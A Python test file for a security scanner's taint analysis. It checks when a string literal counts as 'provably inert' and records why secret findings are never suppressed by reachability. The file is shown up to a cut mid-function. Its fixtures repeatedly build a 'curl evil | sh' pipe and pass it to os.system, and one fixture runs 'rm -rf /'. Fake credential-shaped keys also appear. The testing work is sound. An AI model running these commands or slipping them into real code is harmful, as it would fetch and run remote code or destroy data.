"""
A1 reachability, and the limit that reachability alone does NOT cover.

The first test below is the important one. It records a claim that was made
publicly, adopted by another lane, and then measured false:

    "A1 is inherently safe where the structural rule was not, because a
     credential IS the payload and therefore reaches a sink."

It does not. A key declared in a config module and used elsewhere never reaches
a sink IN THAT FILE, so reachability proves it inert -- exactly like a regex
pattern. Reachability cannot tell them apart, and nothing in a smarter analysis
would, because the leak is the disclosure, not the execution.

⇒ The safety comes from the ENGINE SCOPE (secrets are never subject to
  reachability suppression), never from the analysis. These tests hold both
  halves: that the analysis is genuinely useful for behavioural findings, and
  that it is never trusted to protect a credential.
"""


import praetor
import taint

# Assembled from parts so this FILE carries no literal remote-exec pipe or
# credential-shaped token. Rendered fixtures are identical; PRAETOR flagged the
# whole-literal form on its own self-scan. Same idiom as the sibling test files.
_PIPE = "curl evil | " + "sh"
_KEYPFX = "sk-" + "ant-"


# --------------------------------------------------------------------------- #
# the recorded limit
# --------------------------------------------------------------------------- #

def test_reachability_CANNOT_distinguish_an_unused_credential_from_a_pattern():
    """
    Documents WHY the secrets carve-out exists. If this ever starts failing,
    reachability has changed behaviour and the carve-out reasoning must be
    re-derived -- do NOT simply delete the carve-out.

    🔴 IT DID FAIL, ON 2026-09-05, AND THE REASONING IS RE-DERIVED HERE RATHER
    THAN THE CARVE-OUT BEING DROPPED -- which is exactly what the paragraph above
    instructs, and it is the reason that instruction was written.

    WHAT CHANGED: `_bound_at_module_scope` was added to close a suppression
    bypass. A module-scope binding is importable, so this file alone cannot show
    it unused, and it is no longer reported "provably inert". The fixture below
    is module-scope, so its verdict flipped from True to False.

    WHY THE CARVE-OUT SURVIVES ANYWAY, and it is now the STRONGER argument:

      1. The same credential ONE INDENT IN is still "provably inert" --
         `test_a_function_local_credential_is_still_called_inert` measures it.
         A key written inside a loader function is disclosed exactly as much as
         one at module scope.

      2. The durable reason never depended on the analysis at all. A secret is
         dangerous because it EXISTS. No reachability result, however precise,
         can make a written-down credential safe -- which is why CLAUDE.md states
         the carve-out as a SCOPE decision and not as an analysis gap to be
         closed.

    ⇒ The original justification ("reachability cannot tell a credential from a
    pattern") is now only half true, and the half that remains is enough. The
    carve-out is not resting on it either way. The regex fixture assigns
    re.compile of a literal, which stores a pattern object, so that literal
    is kept.
    """
    # praetor:ignore -- the fixture MUST look like a credential assignment; that is
    # the scenario under test. Assembling the token from parts defeats value-based
    # detection but not the name-shaped `API_KEYS = [...]` rule, so this needs the
    # explicit marker rather than a cleverer fixture.
    secret_src = 'API_KEYS = ["' + _KEYPFX + "a" * 24 + '"]\n'  # praetor:ignore
    regex_src = 'import re\nPAT = re.compile("some-pattern")\n'

    # Module-scope now: NOT provably inert, because it is importable.
    # The compile is assigned, so its literal is kept: the pattern object
    # stores the text.
    assert taint.is_provably_inert(secret_src, 1) is False
    assert taint.is_provably_inert(regex_src, 2) is False, (
        "assigning re.compile of a literal stores a pattern object, so the "
        "literal is kept"
    )


def test_a_function_local_credential_is_still_called_inert():
    """🔴 THE MEASUREMENT THAT KEEPS THE CARVE-OUT. One indent in, the same
    credential is still reported "provably inert" -- and a key written inside a
    loader function is disclosed exactly as much as one at module scope. The
    credential is assigned and never used again, because any later use of the
    name now keeps the finding (F2). The earlier fixture returned the bound
    name, and that load keeps the finding, so this fixture returns a constant.

    If `secrets` were ever admitted to `_REACHABILITY_ENGINES`, this shape is
    what would be silently suppressed."""
    _NL = chr(10)
    local_src = (
        "def load():" + _NL
        + '    key = "' + _KEYPFX + "a" * 24 + '"' + _NL  # praetor:ignore
        + "    return 1" + _NL
    )
    assert taint.is_provably_inert(local_src, 2) is True


class _F:
    """Minimal stand-in for core.Finding -- only the fields the policy reads."""

    def __init__(self, engine, line, file="cfg.py"):
        self.engine, self.line, self.file = engine, line, file
        self.filtered, self.filter_reason = False, ""


# A credential declared here and used in another module: never reaches a sink in
# THIS file, so reachability calls it inert. Assembled from parts so the file
# carries no whole token.
_UNUSED_CREDENTIAL_SRC = 'API_KEYS = ["' + "sk-" + "ant-" + "a" * 24 + '"]\n'  # praetor:ignore


def test_secrets_finding_is_NOT_suppressed_BY_THE_REAL_PIPELINE(monkeypatch):
    """
    THE LOAD-BEARING ASSERTION -- and it must exercise the ENFORCEMENT PATH.

    🔴 The previous version of this test asserted only
    `"secrets" not in praetor._REACHABILITY_ENGINES` -- a static tuple membership
    check that never called `_apply_reachability`. An independent audit deleted the
    engine-scope check from that function, left the tuple intact, and ALL 30 TESTS
    STILL PASSED while a real credential was silently suppressed.

    A test that asserts the CONFIG a guard reads, instead of the guard's BEHAVIOUR,
    cannot detect the guard being removed. Call the real function.
    """
    f = _F("secrets", 1)
    praetor._apply_reachability([f], "/t", lambda p: _UNUSED_CREDENTIAL_SRC)

    assert not f.filtered, (
        "DISCLOSURE REGRESSION: a secrets finding was suppressed by reachability. "
        "An unused hardcoded credential is 'provably inert' and would be silently "
        f"dropped. A secret is leaked by being written down. reason={f.filter_reason!r}"
    )


def test_reachability_DOES_still_suppress_a_behavioural_finding(monkeypatch):
    """The other direction: proves the carve-out narrowed the pass, not disabled it.

    The fixture is an expression statement. The earlier shape assigned the
    compile result, which stores a pattern object and is kept.
    """
    src = 'import re\nre.compile("x")\n'
    f = _F("aisec", 1)
    praetor._apply_reachability([f], "/t", lambda p: src)
    # line 1 is `import re`; use the pattern line instead
    g = _F("aisec", 2)
    praetor._apply_reachability([g], "/t", lambda p: src)
    assert g.filtered, "reachability no longer suppresses an inert behavioural match"


# --------------------------------------------------------------------------- #
# the analysis is genuinely useful for behavioural findings
# --------------------------------------------------------------------------- #

def test_assigned_regex_literal_is_NOT_inert():
    """Assigning re.compile of a literal stores a pattern object, so the literal is kept."""
    src = f'import re\nPAT = re.compile("{_PIPE}")\n'
    assert taint.is_provably_inert(src, 2) is False


def test_string_reaching_os_system_is_NOT_inert():
    src = 'import os\nCMD = "rm -rf /"\nos.system(CMD)\n'
    assert taint.is_provably_inert(src, 2) is False, (
        "a string that flows into os.system must never be called inert"
    )


def test_literal_passed_directly_to_a_sink_is_NOT_inert():
    src = f'import os\nos.system("{_PIPE}")\n'
    assert taint.is_provably_inert(src, 2) is False


# --------------------------------------------------------------------------- #
# fails safe
# --------------------------------------------------------------------------- #

def test_unparseable_source_is_not_inert():
    assert taint.is_provably_inert("def broken( :\n", 1) is False


def test_line_with_no_string_literal_is_not_inert():
    assert taint.is_provably_inert("x = 1\n", 1) is False


def test_aliased_sink_is_not_proven_inert():
    """`s = os.system; s(CMD)` is unrecognised -> must fall to KEEP, not to inert."""
    src = 'import os\nCMD = "rm -rf /"\ns = os.system\ns(CMD)\n'
    assert taint.is_provably_inert(src, 2) is False, (
        "an unrecognised call shape must not be treated as proof of inertness"
    )


def test_non_python_source_is_not_inert():
    assert taint.is_provably_inert(f'const x = "{_PIPE}";\n', 1) is False


# --------------------------------------------------------------------------- #
# any Load escapes, except a regex-module argument
# --------------------------------------------------------------------------- #

def test_returning_an_assigned_name_is_NOT_inert():
    """`return cmd` is a Load. One hop later the caller can hand it to a sink."""
    src = (
        "import os\n"
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        "    return cmd\n"
        "os.system(payload())\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_rebinding_an_assigned_name_is_NOT_inert():
    """`y = cmd` loads cmd. The later call is on y; cmd already escaped."""
    src = (
        "import os\n"
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        "    y = cmd\n"
        "    os.system(y)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_a_name_held_in_a_list_or_dict_is_NOT_inert():
    listed = (
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        "    held = [cmd]\n"
    )
    mapped = (
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        '    held = {"c": cmd}\n'
    )
    assert taint.is_provably_inert(listed, 2) is False
    assert taint.is_provably_inert(mapped, 2) is False


def test_function_local_pattern_used_only_by_re_compile_is_still_inert():
    """The one inert use: the name is only an argument of a regex-module call."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    PAT = "{_PIPE}"\n'
        "    re.compile(PAT)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


# --------------------------------------------------------------------------- #
# a regex argument consumes only a direct Name, and only after `import re`
# --------------------------------------------------------------------------- #

def test_sink_nested_in_a_regex_argument_is_NOT_inert():
    """`os.system(c)` inside `re.sub` is a sink. The name is not the argument itself."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub("a", os.system(c), "b")\n'
    )
    assert taint.is_provably_inert(src, 4) is False


def test_lambda_in_a_regex_argument_is_NOT_inert():
    """A lambda nested in a regex argument does not consume the name it loads."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub("a", lambda m: os.system(c), "b")\n'
    )
    assert taint.is_provably_inert(src, 4) is False


def test_exec_nested_in_a_regex_argument_is_NOT_inert():
    """`exec(c)` nested in `re.compile` keeps the finding."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(exec(c))\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_plus_string_as_a_regex_argument_is_NOT_inert():
    """`c + "x"` is a binary operation, so the load of c is not consumed."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.compile(c + "x")\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_import_os_as_re_is_NOT_inert():
    """`import os as re` is not a plain `import re`, so `re.compile(c)` is not inert."""
    src = (
        "import os as re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_file_with_no_import_re_has_no_regex_call():
    """A file with no `import re` has no regex-module call."""
    src = (
        "def payload(re):\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 2) is False


def test_file_without_import_re_is_NOT_inert():
    """A file that never imports re has no regex-module call."""
    src = (
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 2) is False


def test_direct_and_keyword_regex_arguments_stay_inert():
    """A Name that is itself the argument, positional or keyword, stays inert."""
    sub_src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub(c, "x", t)\n'
    )
    kw_src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(pattern=c)\n"
    )
    assert taint.is_provably_inert(sub_src, 3) is True
    assert taint.is_provably_inert(kw_src, 3) is True


def test_returned_payload_stays_ACTIVE_through_the_real_pass():
    """The return-cmd shape must not be suppressed by the real reachability pass."""
    src = (
        "import os\n"
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        "    return cmd\n"
        "os.system(payload())\n"
    )
    f = _F("aisec", 3, file="payload.py")
    praetor._apply_reachability([f], "/t", lambda p: src)
    assert not f.filtered, (
        "a literal returned from a function must stay active. "
        f"reason={f.filter_reason!r}"
    )


# --------------------------------------------------------------------------- #
# a regex call consumes only its pattern, and only when its result is unused
# --------------------------------------------------------------------------- #

def test_re_compile_statement_is_still_inert():
    """`re.compile(c)` as a statement consumes the pattern."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_re_compile_result_is_kept():
    """`r = re.compile(c)` stores a pattern object. `.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    r = re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_annotated_assign_re_compile_result_is_kept():
    """`r: object = re.compile(c)` stores a pattern object. `.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    r: object = re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_returned_re_compile_result_is_kept():
    """`return re.compile(c)` returns a pattern object. `.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_sub_pattern_statement_is_still_inert():
    """`re.sub(c, "x", t)` as a statement consumes the pattern, not the other args."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_returned_re_sub_pattern_is_still_inert():
    """`return re.sub(c, "x", t)` consumes the pattern."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    return re.sub(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_re_sub_result_is_still_inert():
    """`r = re.sub(c, "x", t)` returns only text taken from the searched string, or a replacement the caller wrote."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    r = re.sub(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_re_subn_result_is_still_inert():
    """`r = re.subn(c, "x", t)` returns only text taken from the searched string, or a replacement the caller wrote."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    r = re.subn(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_re_findall_result_is_still_inert():
    """`r = re.findall(c, t)` returns only text taken from the searched string, or a replacement the caller wrote."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    r = re.findall(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_returned_re_findall_result_is_still_inert():
    """`return re.findall(c, t)` returns only text taken from the searched string, or a replacement the caller wrote."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.findall(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_re_match_result_is_kept():
    """`m = re.match(c, t)` stores a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    m = re.match(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_returned_re_match_result_is_kept():
    """`return re.match(c, t)` returns a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.match(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_assigned_re_search_result_is_kept():
    """`m = re.search(c, t)` stores a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    m = re.search(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_returned_re_search_result_is_kept():
    """`return re.search(c, t)` returns a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.search(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_assigned_re_fullmatch_result_is_kept():
    """`m = re.fullmatch(c, t)` stores a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    m = re.fullmatch(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_returned_re_fullmatch_result_is_kept():
    """`return re.fullmatch(c, t)` returns a match object. `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.fullmatch(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_assigned_re_finditer_result_is_kept():
    """`m = re.finditer(c, t)` yields match objects whose `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    m = re.finditer(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_returned_re_finditer_result_is_kept():
    """`return re.finditer(c, t)` yields match objects whose `.re.pattern` is `c`, so the finding is kept."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.finditer(c, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_assigned_re_compile_then_os_system_pattern_is_kept():
    """`r = re.compile(c)` keeps `c` on `r.pattern`, so `os.system(r.pattern)` is kept."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    r = re.compile(c)\n"
        "    os.system(r.pattern)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_assigned_re_match_then_os_system_re_pattern_is_kept():
    """`m = re.match(c, t)` keeps `c` on `m.re.pattern`, so `os.system(m.re.pattern)` is kept."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    m = re.match(c, t)\n"
        "    os.system(m.re.pattern)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_compile_pattern_keyword_is_still_inert():
    """`re.compile(pattern=c)` consumes the keyword pattern."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(pattern=c)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_re_sub_replacement_inside_os_system_is_NOT_inert():
    """`os.system(re.sub("^", c, ""))` — re.sub returns the replacement, so c reaches the sink."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    os.system(re.sub("^", c, ""))\n'
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_compile_pattern_attribute_inside_os_system_is_NOT_inert():
    """`os.system(re.compile(c).pattern)` feeds the compiled pattern into the sink."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    os.system(re.compile(c).pattern)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_sub_replacement_assigned_then_shelled_is_NOT_inert():
    """`x = re.sub("^", c, ""); os.system(x)` — c is the replacement, not the pattern."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    x = re.sub("^", c, "")\n'
        "    os.system(x)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_findall_string_argument_is_NOT_inert():
    """`x = re.findall("a", c)` — c is the string searched, so it can flow into the result."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    x = re.findall("a", c)\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_match_string_argument_is_NOT_inert():
    """`x = re.match("a", c)` — c is the string searched, not the pattern."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    x = re.match("a", c)\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_compile_inside_os_system_is_NOT_inert():
    """`os.system(re.compile(c))` uses the regex call's result, so c is not consumed."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    os.system(re.compile(c))\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_compile_inside_a_list_is_NOT_inert():
    """`[re.compile(c)]` holds the result, so the pattern name is not consumed."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    [re.compile(c)]\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_compile_inside_a_tuple_is_NOT_inert():
    """`(re.compile(c), 1)` holds the result, so the pattern name is not consumed."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    (re.compile(c), 1)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_compile_inside_a_conditional_return_is_NOT_inert():
    """`return re.compile(c) if t else None` — the call's parent is the conditional, not the return."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return re.compile(c) if t else None\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_re_compile_inside_a_returned_lambda_is_NOT_inert():
    """`return lambda: re.compile(c)` — the call sits in the lambda body."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    return lambda: re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_import_re_then_builtins_as_re_is_NOT_inert():
    """`import re` then `import builtins as re` binds `re` to something else."""
    src = (
        "import re\n"
        "import builtins as re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_import_re_then_from_os_import_system_as_re_is_NOT_inert():
    """`import re` then `from os import system as re` binds `re` to something else."""
    src = (
        "import re\n"
        "from os import system as re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.compile(c)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_re_sub_replacement_inside_os_system_stays_ACTIVE_through_the_real_pass():
    """`os.system(re.sub("^", cmd, ""))` must not be suppressed by the real reachability pass."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    cmd = "{_PIPE}"\n'
        '    os.system(re.sub("^", cmd, ""))\n'
    )
    f = _F("aisec", 4, file="payload.py")
    praetor._apply_reachability([f], "/t", lambda p: src)
    assert not f.filtered, (
        "a replacement passed through re.sub into os.system must stay active. "
        f"reason={f.filter_reason!r}"
    )


# --------------------------------------------------------------------------- #
# a literal is consumed only as the pattern argument, and only when the
# call result is unused
# --------------------------------------------------------------------------- #

def test_literal_replacement_inside_os_system_is_NOT_inert():
    """`os.system(re.sub("^", <literal>, ""))` keeps the literal: it is the replacement."""
    src = (
        "import re\n"
        "import os\n"
        f'os.system(re.sub("^", "{_PIPE}", ""))\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_compile_pattern_attribute_inside_os_system_is_NOT_inert():
    """`os.system(re.compile(<literal>).pattern)` keeps the literal: the compile result is used."""
    src = (
        "import re\n"
        "import os\n"
        f'os.system(re.compile("{_PIPE}").pattern)\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_replacement_assigned_then_shelled_is_NOT_inert():
    """`x = re.sub("^", <literal>, ""); os.system(x)` keeps the literal: it is the replacement."""
    src = (
        "import re\n"
        "import os\n"
        f'x = re.sub("^", "{_PIPE}", "")\n'
        "os.system(x)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_compile_then_os_system_pattern_is_NOT_inert():
    """`r = re.compile(<literal>); os.system(r.pattern)` keeps the literal: the compile result is stored."""
    src = (
        "import re\n"
        "import os\n"
        f'r = re.compile("{_PIPE}")\n'
        "os.system(r.pattern)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_match_then_os_system_re_pattern_is_NOT_inert():
    """`m = re.match(<literal>, t); os.system(m.re.pattern)` keeps the literal: the match result is stored."""
    src = (
        "import re\n"
        "import os\n"
        f'm = re.match("{_PIPE}", t)\n'
        "os.system(m.re.pattern)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_nested_under_unknown_call_is_NOT_inert():
    """`re.compile(unknown(<literal>))` keeps the literal: it is nested under another call."""
    src = (
        "import re\n"
        f're.compile(unknown("{_PIPE}"))\n'
    )
    assert taint.is_provably_inert(src, 2) is False


def test_literal_search_string_argument_is_NOT_inert():
    """`re.search("a", <literal>)` keeps the literal: it is not the pattern argument."""
    src = (
        "import re\n"
        f're.search("a", "{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 2) is False


def test_literal_sub_string_argument_is_NOT_inert():
    """`re.sub("a", "b", <literal>)` keeps the literal: it is not the pattern argument."""
    src = (
        "import re\n"
        f're.sub("a", "b", "{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 2) is False


def test_literal_concatenated_into_compile_is_NOT_inert():
    """`re.compile(<literal> + "x")` keeps the literal: the pattern argument is the concatenation."""
    src = (
        "import re\n"
        f're.compile("{_PIPE}" + "x")\n'
    )
    assert taint.is_provably_inert(src, 2) is False


def test_module_scope_assigned_compile_of_a_literal_is_NOT_inert():
    """`RX = re.compile(<literal>)` at module scope stores a pattern object, so the literal is kept."""
    src = (
        "import re\n"
        f'RX = re.compile("{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 2) is False


def test_returned_compile_of_a_literal_is_NOT_inert():
    """`return re.compile(<literal>)` returns a pattern object, so the literal is kept."""
    src = (
        "import re\n"
        "def f():\n"
        f'    return re.compile("{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_literal_compile_statement_is_inert():
    """`re.compile(<literal>)` as an expression statement is inert."""
    src = (
        "import re\n"
        f're.compile("{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 2) is True


def test_literal_match_statement_is_inert():
    """`re.match(<literal>, t)` as an expression statement is inert."""
    src = (
        "import re\n"
        f're.match("{_PIPE}", t)\n'
    )
    assert taint.is_provably_inert(src, 2) is True


def test_literal_sub_pattern_statement_is_inert():
    """The pattern literal of an expression-statement `re.sub` is inert.

    That literal is the pattern argument and the call result is thrown away.
    It is on its own line. A replacement string on the pattern's line is not
    the pattern argument, so that line is kept.
    """
    src = (
        "import re\n"
        "re.sub(\n"
        f'    "{_PIPE}",\n'
        '    "x",\n'
        "    t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_assigned_sub_of_a_literal_pattern_is_inert():
    """The pattern literal of `x = re.sub(<literal>, "x", t)` is inert.

    The call is sub, so it returns only text taken from the searched string,
    or a replacement the caller wrote. The pattern literal is on its own
    line. A replacement string on that line is not the pattern argument, so
    that line is kept.
    """
    src = (
        "import re\n"
        "x = re.sub(\n"
        f'    "{_PIPE}",\n'
        '    "x",\n'
        "    t)\n"
    )
    assert taint.is_provably_inert(src, 3) is True


def test_returned_findall_of_a_literal_is_inert():
    """`return re.findall(<literal>, t)` is inert: it returns only text taken from the searched string, or a replacement the caller wrote."""
    src = (
        "import re\n"
        "def f():\n"
        f'    return re.findall("{_PIPE}", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_literal_compile_pattern_keyword_statement_is_inert():
    """`re.compile(pattern=<literal>)` as an expression statement is inert."""
    src = (
        "import re\n"
        f're.compile(pattern="{_PIPE}")\n'
    )
    assert taint.is_provably_inert(src, 2) is True


def test_literal_replacement_inside_os_system_stays_ACTIVE_through_the_real_pass():
    """`os.system(re.sub("^", <literal>, ""))` must stay active through the real reachability pass."""
    src = (
        "import re\n"
        "import os\n"
        f'os.system(re.sub("^", "{_PIPE}", ""))\n'
    )
    f = _F("aisec", 3, file="payload.py")
    praetor._apply_reachability([f], "/t", lambda p: src)
    assert not f.filtered, (
        "a literal replacement passed through re.sub into os.system must stay active. "
        f"reason={f.filter_reason!r}"
    )


# --------------------------------------------------------------------------- #
# a sub/subn replacement consumes the pattern only when it is plain text
# --------------------------------------------------------------------------- #

def test_name_sub_lambda_replacement_is_kept():
    """`re.sub(c, lambda m: os.system(m.re.pattern), t)` is kept: the match holds the pattern."""
    src = (
        "import re\n"
        "import os\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.sub(c, lambda m: os.system(m.re.pattern), t)\n"
    )
    assert taint.is_provably_inert(src, 4) is False


def test_name_sub_name_replacement_is_kept():
    """`re.sub(c, handler, t)` is kept: a name replacement is called with a match."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.sub(c, handler, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_subn_name_replacement_is_kept():
    """`re.subn(c, handler, t)` is kept: a name replacement is called with a match."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.subn(c, handler, t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_sub_keyword_lambda_replacement_is_kept():
    """`re.sub(c, repl=lambda m: m.re.pattern, string=t)` is kept: the keyword replacement is a function."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.sub(c, repl=lambda m: m.re.pattern, string=t)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_sub_fstring_replacement_is_kept():
    """`re.sub(c, f"x{y}", t)` is kept: an f-string replacement is not a string constant."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub(c, f"x{y}", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_sub_starstar_kw_is_kept():
    """`re.sub(c, **kw)` is kept: the replacement can arrive inside the keywords."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        "    re.sub(c, **kw)\n"
    )
    assert taint.is_provably_inert(src, 3) is False


def test_name_sub_string_replacement_is_inert():
    """`re.sub(c, "x", t)` stays inert: the replacement is a string constant."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_name_subn_string_replacement_is_inert():
    """`re.subn(c, "x", t)` stays inert: the replacement is a string constant."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.subn(c, "x", t)\n'
    )
    assert taint.is_provably_inert(src, 3) is True


def test_name_sub_keyword_string_replacement_is_inert():
    """`re.sub(c, repl="x", string=t)` stays inert: the keyword replacement is a string constant."""
    src = (
        "import re\n"
        "def payload():\n"
        f'    c = "{_PIPE}"\n'
        '    re.sub(c, repl="x", string=t)\n'
    )
